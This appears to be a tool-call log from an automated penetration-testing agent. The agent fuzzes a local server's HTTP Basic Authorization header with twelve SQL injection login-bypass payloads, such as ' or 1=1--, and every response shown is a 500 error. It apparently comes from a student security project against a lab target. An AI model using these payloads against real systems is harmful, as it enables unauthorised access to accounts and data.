# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3Mr2hYyluOuYpKrbOS9kK4eE9Cl
- **Identifier**: auth_sqli_variants

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 3
delay-seconds: 0
form: {}
fuzztag: true
headers:
    Authorization: Basic {{params(b64)}}
https: auto
max-body-size: 4096
max-requests: 12
method: GET
query: {}
redirect-times: 3
runtime_id: 4eefb7c4-a359-415f-b982-9292df1f0691
timeout: 10
url: http://127.0.0.1:32852/
variables:
    b64:
        - '{{base64(admin''--:x)}}'
        - '{{base64(admin:'')}}'
        - '{{base64('' or 1=1--:x)}}'
        - '{{base64(admin'' or ''1''=''1:x)}}'
        - '{{base64(admin"--:x)}}'
        - '{{base64(admin:x)}}'
        - '{{base64(admin)}}'
        - '{{base64(:)}}'
        - '{{base64(admin''--)}}'
        - '{{base64(x:x)}}'
        - '{{base64(*)}}'
        - '{{base64(admin:{{={"user":"admin","pass":"x"}=}})}}'
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 610,
      "duration_ms": 18,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET / HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nAuthorization: Basic {{base64(admin'--:x)}}\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 215,
      "request_truncated": false,
      "response": "HTTP/1.1 500 Internal Server Error\r\nDate: Fri, 04 Dec 2026 03:08:08 GMT\r\nServer: Apache/2.4.25 (Debian)\r\nConnection: close\r\nContent-Type: text/html; charset=iso-8859-1\r\nContent-Length: 610\r\n\r\n\u003c!DOCTYPE HTML PUBLIC \"-//IETF//DTD HTML 2.0//EN\"\u003e\n\u003chtml\u003e\u003chead\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003c/head\u003e\u003cbody\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error or\nmisconfiguration and was unable to complete\nyour request.\u003c/p\u003e\n\u003cp\u003ePlease contact the server administrator at \n webmaster@localhost to inform them of the time this error occurred,\n and the actions you performed just before this error.\u003c/p\u003e\n\u003cp\u003eMore information about this error may be available\nin the server error log.\u003c/p\u003e\n\u003chr\u003e\n\u003caddress\u003eApache/2.4.25 (Debian) Server at 127.0.0.1 Port 32852\u003c/address\u003e\n\u003c/body\u003e\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-942752259.txt",
      "response_preview": "HTTP/1.1 500 Internal Server Error\r\nDate: Fri, 04 Dec 2026 03:08:08 GMT\r\nServer: Apache/2.4.25 (Debian)\r\nConnection: close\r\nContent-Type: text/html; charset=iso-8859-1\r\nContent-Length: 610\r\n\r\n\u003c!DOCTYPE HTML PUBLIC \"-//IETF//DTD HTML 2.0//EN\"\u003e\n\u003chtml\u003e\u003chead\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003c/head\u003e\u003cbody\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error or\nmisconfiguration and was unable to complete\nyour request.\u003c/p\u003e\n\u003cp\u003ePlease contact the server administrator at \n webmaster@localhost to inform them of the time this error occurred,\n and the actions you performed just before this error.\u003c/p\u003e\n\u003cp\u003eMore information about this error may be available\nin the server error log.\u003c/p\u003e\n\u003chr\u003e\n\u003caddress\u003eApache/2.4.25 (Debian) Server at 127.0.0.1 Port 32852\u003c/address\u003e\n\u003c/body\u003e\u003c/html\u003e\n",
      "response_received": true,
      "response_size": 802,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:32852/"
    },
    {
      "artifact_error": null,
      "body_size": 610,
      "duration_ms": 4,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET / HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nAuthorization: Basic {{base64(admin:')}}\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 212,
      "request_truncated": false,
      "response": "HTTP/1.1 500 Internal Server Error\r\nDate: Fri, 04 Dec 2026 03:08:08 GMT\r\nServer: Apache/2.4.25 (Debian)\r\nConnection: close\r\nContent-Type: text/html; charset=iso-8859-1\r\nContent-Length: 610\r\n\r\n\u003c!DOCTYPE HTML PUBLIC \"-//IETF//DTD HTML 2.0//EN\"\u003e\n\u003chtml\u003e\u003chead\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003c/head\u003e\u003cbody\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error or\nmisconfiguration and was unable to complete\nyour request.\u003c/p\u003e\n\u003cp\u003ePlease contact the server administrator at \n webmaster@localhost to inform them of the time this error occurred,\n and the actions you performed just before this error.\u003c/p\u003e\n\u003cp\u003eMore information about this error may be available\nin the server error log.\u003c/p\u003e\n\u003chr\u003e\n\u003caddress\u003eApache/2.4.25 (Debian) Server at 127.0.0.1 Port 32852\u003c/address\u003e\n\u003c/body\u003e\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3054851927.txt",
      "response_preview": "HTTP/1.1 500 Internal Server Error\r\nDate: Fri, 04 Dec 2026 03:08:08 GMT\r\nServer: Apache/2.4.25 (Debian)\r\nConnection: close\r\nContent-Type: text/html; charset=iso-8859-1\r\nContent-Length: 610\r\n\r\n\u003c!DOCTYPE HTML PUBLIC \"-//IETF//DTD HTML 2.0//EN\"\u003e\n\u003chtml\u003e\u003chead\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003c/head\u003e\u003cbody\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error or\nmisconfiguration and was unable to complete\nyour request.\u003c/p\u003e\n\u003cp\u003ePlease contact the server administrator at \n webmaster@localhost to inform them of the time this error occurred,\n and the actions you performed just before this error.\u003c/p\u003e\n\u003cp\u003eMore information about this error may be available\nin the server error log.\u003c/p\u003e\n\u003chr\u003e\n\u003caddress\u003eApache/2.4.25 (Debian) Server at 127.0.0.1 Port 32852\u003c/address\u003e\n\u003c/body\u003e\u003c/html\u003e\n",
      "response_received": true,
      "response_size": 802,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:32852/"
    },
    {
      "artifact_error": null,
      "body_size": 610,
      "duration_ms": 9,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET / HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nAuthorization: Basic {{base64(' or 1=1--:x)}}\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 217,
      "request_truncated": false,
      "response": "HTTP/1.1 500 Internal Server Error\r\nDate: Fri, 04 Dec 2026 03:08:08 GMT\r\nServer: Apache/2.4.25 (Debian)\r\nConnection: close\r\nContent-Type: text/html; charset=iso-8859-1\r\nContent-Length: 610\r\n\r\n\u003c!DOCTYPE HTML PUBLIC \"-//IETF//DTD HTML 2.0//EN\"\u003e\n\u003chtml\u003e\u003chead\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003c/head\u003e\u003cbody\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error or\nmisconfiguration and was unable to complete\nyour request.\u003c/p\u003e\n\u003cp\u003ePlease contact the server administrator at \n webmaster@localhost to inform them of the time this error occurred,\n and the actions you performed just before this error.\u003c/p\u003e\n\u003cp\u003eMore information about this error may be available\nin the server error log.\u003c/p\u003e\n\u003chr\u003e\n\u003caddress\u003eApache/2.4.25 (Debian) Server at 127.0.0.1 Port 32852\u003c/address\u003e\n\u003c/body\u003e\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-99130101.txt",
      "response_preview": "HTTP/1.1 500 Internal Server Error\r\nDate: Fri, 04 Dec 2026 03:08:08 GMT\r\nServer: Apache/2.4.25 (Debian)\r\nConnection: close\r\nContent-Type: text/html; charset=iso-8859-1\r\nContent-Length: 610\r\n\r\n\u003c!DOCTYPE HTML PUBLIC \"-//IETF//DTD HTML 2.0//EN\"\u003e\n\u003chtml\u003e\u003chead\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003c/head\u003e\u003cbody\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error or\nmisconfiguration and was unable to complete\nyour request.\u003c/p\u003e\n\u003cp\u003ePlease contact the server administrator at \n webmaster@localhost to inform them of the time this error occurred,\n and the actions you performed just before this error.\u003c/p\u003e\n\u003cp\u003eMore information about this error may be available\nin the server error log.\u003c/p\u003e\n\u003chr\u003e\n\u003caddress\u003eApache/2.4.25 (Debian) Server at 127.0.0.1 Port 32852\u003c/address\u003e\n\u003c/body\u003e\u003c/html\u003e\n",
      "response_received": true,
      "response_size": 802,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:32852/"
    },
    {
      "artifact_error": null,
      "body_size": 610,
      "duration_ms": 12,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET / HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nAuthorization: Basic {{base64(admin' or '1'='1:x)}}\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 223,
      "request_truncated": false,
      "response": "HTTP/1.1 500 Internal Server Error\r\nDate: Fri, 04 Dec 2026 03:08:08 GMT\r\nServer: Apache/2.4.25 (Debian)\r\nConnection: close\r\nContent-Type: text/html; charset=iso-8859-1\r\nContent-Length: 610\r\n\r\n\u003c!DOCTYPE HTML PUBLIC \"-//IETF//DTD HTML 2.0//EN\"\u003e\n\u003chtml\u003e\u003chead\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003c/head\u003e\u003cbody\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error or\nmisconfiguration and was unable to complete\nyour request.\u003c/p\u003e\n\u003cp\u003ePlease contact the server administrator at \n webmaster@localhost to inform them of the time this error occurred,\n and the actions you performed just before this error.\u003c/p\u003e\n\u003cp\u003eMore information about this error may be available\nin the server error log.\u003c/p\u003e\n\u003chr\u003e\n\u003caddress\u003eApache/2.4.25 (Debian) Server at 127.0.0.1 Port 32852\u003c/address\u003e\n\u003c/body\u003e\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-4172582209.txt",
      "response_preview": "HTTP/1.1 500 Internal Server Error\r\nDate: Fri, 04 Dec 2026 03:08:08 GMT\r\nServer: Apache/2.4.25 (Debian)\r\nConnection: close\r\nContent-Type: text/html; charset=iso-8859-1\r\nContent-Length: 610\r\n\r\n\u003c!DOCTYPE HTML PUBLIC \"-//IETF//DTD HTML 2.0//EN\"\u003e\n\u003chtml\u003e\u003chead\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003c/head\u003e\u003cbody\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error or\nmisconfiguration and was unable to complete\nyour request.\u003c/p\u003e\n\u003cp\u003ePlease contact the server administrator at \n webmaster@localhost to inform them of the time this error occurred,\n and the actions you performed just before this error.\u003c/p\u003e\n\u003cp\u003eMore information about this error may be available\nin the server error log.\u003c/p\u003e\n\u003chr\u003e\n\u003caddress\u003eApache/2.4.25 (Debian) Server at 127.0.0.1 Port 32852\u003c/address\u003e\n\u003c/body\u003e\u003c/html\u003e\n",
      "response_received": true,
      "response_size": 802,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:32852/"
    },
    {
      "artifact_error": null,
      "body_size": 610,
      "duration_ms": 8,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET / HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nAuthorization: Basic {{base64(admin\"--:x)}}\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 215,
      "request_truncated": false,
      "response": "HTTP/1.1 500 Internal Server Error\r\nDate: Fri, 04 Dec 2026 03:08:08 GMT\r\nServer: Apache/2.4.25 (Debian)\r\nConnection: close\r\nContent-Type: text/html; charset=iso-8859-1\r\nContent-Length: 610\r\n\r\n\u003c!DOCTYPE HTML PUBLIC \"-//IETF//DTD HTML 2.0//EN\"\u003e\n\u003chtml\u003e\u003chead\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003c/head\u003e\u003cbody\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error or\nmisconfiguration and was unable to complete\nyour request.\u003c/p\u003e\n\u003cp\u003ePlease contact the server administrator at \n webmaster@localhost to inform them of the time this error occurred,\n and the actions you performed just before this error.\u003c/p\u003e\n\u003cp\u003eMore information about this error may be available\nin the server error log.\u003c/p\u003e\n\u003chr\u003e\n\u003caddress\u003eApache/2.4.25 (Debian) Server at 127.0.0.1 Port 32852\u003c/address\u003e\n\u003c/body\u003e\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1529628952.txt",
      "response_preview": "HTTP/1.1 500 Internal Server Error\r\nDate: Fri, 04 Dec 2026 03:08:08 GMT\r\nServer: Apache/2.4.25 (Debian)\r\nConnection: close\r\nContent-Type: text/html; charset=iso-8859-1\r\nContent-Length: 610\r\n\r\n\u003c!DOCTYPE HTML PUBLIC \"-//IETF//DTD HTML 2.0//EN\"\u003e\n\u003chtml\u003e\u003chead\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003c/head\u003e\u003cbody\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error or\nmisconfiguration and was unable to complete\nyour request.\u003c/p\u003e\n\u003cp\u003ePlease contact the server administrator at \n webmaster@localhost to inform them of the time this error occurred,\n and the actions you performed just before this error.\u003c/p\u003e\n\u003cp\u003eMore information about this error may be available\nin the server error log.\u003c/p\u003e\n\u003chr\u003e\n\u003caddress\u003eApache/2.4.25 (Debian) Server at 127.0.0.1 Port 32852\u003c/address\u003e\n\u003c/body\u003e\u003c/html\u003e\n",
      "response_received": true,
      "response_size": 802,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:32852/"
    },
    {
      "artifact_error": null,
      "body_size": 610,
      "duration_ms": 8,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 6,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET / HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nAuthorization: Basic {{base64(admin:x)}}\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 212,
      "request_truncated": false,
      "response": "HTTP/1.1 500 Internal Server Error\r\nDate: Fri, 04 Dec 2026 03:08:08 GMT\r\nServer: Apache/2.4.25 (Debian)\r\nConnection: close\r\nContent-Type: text/html; charset=iso-8859-1\r\nContent-Length: 610\r\n\r\n\u003c!DOCTYPE HTML PUBLIC \"-//IETF//DTD HTML 2.0//EN\"\u003e\n\u003chtml\u003e\u003chead\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003c/head\u003e\u003cbody\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error or\nmisconfiguration and was unable to complete\nyour request.\u003c/p\u003e\n\u003cp\u003ePlease contact the server administrator at \n webmaster@localhost to inform them of the time this error occurred,\n and the actions you performed just before this error.\u003c/p\u003e\n\u003cp\u003eMore information about this error may be available\nin the server error log.\u003c/p\u003e\n\u003chr\u003e\n\u003caddress\u003eApache/2.4.25 (Debian) Server at 127.0.0.1 Port 32852\u003c/address\u003e\n\u003c/body\u003e\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3075483725.txt",
      "response_preview": "HTTP/1.1 500 Internal Server Error\r\nDate: Fri, 04 Dec 2026 03:08:08 GMT\r\nServer: Apache/2.4.25 (Debian)\r\nConnection: close\r\nContent-Type: text/html; charset=iso-8859-1\r\nContent-Length: 610\r\n\r\n\u003c!DOCTYPE HTML PUBLIC \"-//IETF//DTD HTML 2.0//EN\"\u003e\n\u003chtml\u003e\u003chead\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003c/head\u003e\u003cbody\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error or\nmisconfiguration and was unable to complete\nyour request.\u003c/p\u003e\n\u003cp\u003ePlease contact the server administrator at \n webmaster@localhost to inform them of the time this error occurred,\n and the actions you performed just before this error.\u003c/p\u003e\n\u003cp\u003eMore information about this error may be available\nin the server error log.\u003c/p\u003e\n\u003chr\u003e\n\u003caddress\u003eApache/2.4.25 (Debian) Server at 127.0.0.1 Port 32852\u003c/address\u003e\n\u003c/body\u003e\u003c/html\u003e\n",
      "response_received": true,
      "response_size": 802,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,


... [truncated 6665 tokens, 57459 bytes and 952 lines from the middle; inspect artifacts (see ARTIFACT: paths)] ...

00 Internal Server Error\r\nDate: Fri, 04 Dec 2026 03:08:08 GMT\r\nServer: Apache/2.4.25 (Debian)\r\nConnection: close\r\nContent-Type: text/html; charset=iso-8859-1\r\nContent-Length: 610\r\n\r\n\u003c!DOCTYPE HTML PUBLIC \"-//IETF//DTD HTML 2.0//EN\"\u003e\n\u003chtml\u003e\u003chead\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003c/head\u003e\u003cbody\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error or\nmisconfiguration and was unable to complete\nyour request.\u003c/p\u003e\n\u003cp\u003ePlease contact the server administrator at \n webmaster@localhost to inform them of the time this error occurred,\n and the actions you performed just before this error.\u003c/p\u003e\n\u003cp\u003eMore information about this error may be available\nin the server error log.\u003c/p\u003e\n\u003chr\u003e\n\u003caddress\u003eApache/2.4.25 (Debian) Server at 127.0.0.1 Port 32852\u003c/address\u003e\n\u003c/body\u003e\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3880721306.txt",
      "response_preview": "HTTP/1.1 500 Internal Server Error\r\nDate: Fri, 04 Dec 2026 03:08:08 GMT\r\nServer: Apache/2.4.25 (Debian)\r\nConnection: close\r\nContent-Type: text/html; charset=iso-8859-1\r\nContent-Length: 610\r\n\r\n\u003c!DOCTYPE HTML PUBLIC \"-//IETF//DTD HTML 2.0//EN\"\u003e\n\u003chtml\u003e\u003chead\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003c/head\u003e\u003cbody\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error or\nmisconfiguration and was unable to complete\nyour request.\u003c/p\u003e\n\u003cp\u003ePlease contact the server administrator at \n webmaster@localhost to inform them of the time this error occurred,\n and the actions you performed just before this error.\u003c/p\u003e\n\u003cp\u003eMore information about this error may be available\nin the server error log.\u003c/p\u003e\n\u003chr\u003e\n\u003caddress\u003eApache/2.4.25 (Debian) Server at 127.0.0.1 Port 32852\u003c/address\u003e\n\u003c/body\u003e\u003c/html\u003e\n",
      "response_received": true,
      "response_size": 802,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:32852/"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-2202489482.txt",
  "request_completed_count": 12,
  "request_count": 12,
  "request_sent_count": 12,
  "response_received_count": 12,
  "status_code_distribution": {
    "500": 12
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 12 requests, concurrent=3 ===
[info] [2/12] http://127.0.0.1:32852/ -> status=500, body=610 bytes, duration=4ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/12] http://127.0.0.1:32852/ -> status=500, body=610 bytes, duration=9ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [1/12] http://127.0.0.1:32852/ -> status=500, body=610 bytes, duration=18ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/12] http://127.0.0.1:32852/ -> status=500, body=610 bytes, duration=12ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [5/12] http://127.0.0.1:32852/ -> status=500, body=610 bytes, duration=8ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [6/12] http://127.0.0.1:32852/ -> status=500, body=610 bytes, duration=8ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [7/12] http://127.0.0.1:32852/ -> status=500, body=610 bytes, duration=5ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [8/12] http://127.0.0.1:32852/ -> status=500, body=610 bytes, duration=13ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [9/12] http://127.0.0.1:32852/ -> status=500, body=610 bytes, duration=15ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [10/12] http://127.0.0.1:32852/ -> status=500, body=610 bytes, duration=13ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [11/12] http://127.0.0.1:32852/ -> status=500, body=610 bytes, duration=12ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [12/12] http://127.0.0.1:32852/ -> status=500, body=610 bytes, duration=13ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-2202489482.txt
[info] === Batch Request Summary ===
Total: 12, Sent: 12, Responses: 12, Filtered: 0, Transport errors: 0
Status distribution: map[500:12]

--- Request #1 ---
URL: http://127.0.0.1:32852/
Path: /
HTTPS: false
Status: 500
Size: 610 bytes
Duration: 18ms
request #1 packet (preview):
GET / HTTP/1.1
Host: 127.0.0.1:32852
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Authorization: Basic {{base64(admin'--:x)}}


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-942752259.txt
Response:
HTTP/1.1 500 Internal Server Error
Date: Fri, 04 Dec 2026 03:08:08 GMT
Server: Apache/2.4.25 (Debian)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 610

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>500 Internal Server Error</title>
</head><body>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error or
misconfiguration and was unable to complete
your request.</p>
<p>Please contact the server administrator at 
 webmaster@localhost to inform them of the time this error occurred,
 and the actions you performed just before this error.</p>
<p>More information about this error may be available
in the server error log.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32852</address>
</body></html>


--- Request #2 ---
URL: http://127.0.0.1:32852/
Path: /
HTTPS: false
Status: 500
Size: 610 bytes
Duration: 4ms
request #2 packet (preview):
GET / HTTP/1.1
Host: 127.0.0.1:32852
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Authorization: Basic {{base64(admin:')}}


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3054851927.txt
Response:
HTTP/1.1 500 Internal Server Error
Date: Fri, 04 Dec 2026 03:08:08 GMT
Server: Apache/2.4.25 (Debian)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 610

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>500 Internal Server Error</title>
</head><body>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error or
misconfiguration and was unable to complete
your request.</p>
<p>Please contact the server administrator at 
 webmaster@localhost to inform them of the time this error occurred,
 and the actions you performed just before this error.</p>
<p>More information about this error may be available
in the server error log.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32852</address>
</body></html>


--- Request #3 ---
URL: http://127.0.0.1:32852/
Path: /
HTTPS: false
Status: 500
Size: 610 bytes
Duration: 9ms
request #3 packet (preview):
GET / HTTP/1.1
Host: 127.0.0.1:32852
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Authorization: Basic {{base64(' or 1=1--:x)}}


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-99130101.txt
Response:
HTTP/1.1 500 Internal Server Error
Date: Fri, 04 Dec 2026 03:08:08 GMT
Server: Apache/2.4.25 (Debian)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 610

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>500 Internal Server Error</title>
</head><body>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error or
misconfiguration and was unable to complete
your request.</p>
<p>Please contact the server administrator at 
 webmaster@localhost to inform them of the time this error occurred,
 and the actions you performed just before this error.</p>
<p>More information about this error may be available
in the server error log.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32852</address>
</body></html>


--- Request #4 ---
URL: http://127.0.0.1:32852/
Path: /
HTTPS: false
Status: 500
Size: 610 bytes
Duration: 12ms
request #4 packet (preview):
GET / HTTP/1.1
Host: 127.0.0.1:32852
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Authorization: Basic {{base64(admin' or '1'='1:x)}}


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-4172582209.txt
Response:
HTTP/1.1 500 Internal Server Error
Date: Fri, 04 Dec 2026 03:08:08 GMT
Server: Apache/2.4.25 (Debian)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 610

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>500 Internal Server Error</title>
</head><body>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error or
misconfiguration and was unable to complete
your request.</p>
<p>Please contact the server administrator at 
 webmaster@localhost to inform them of the time this error occurred,
 and the actions you performed just before this error.</p>
<p>More information about this error may be available
in the server error log.</p>
<hr>
<address>Apache/2.4.25 (Debian) Server at 127.0.0.1 Port 32852</address>
</body></html>


--- Request #5 ---
URL: http://127.0.0.1:32852/
Path: /
HTTPS: false
Status: 500
Size: 610 bytes
Duration: 8ms
request #5 packet (preview):
GET / HTTP/1.1
Host: 127.0.0.1:32852
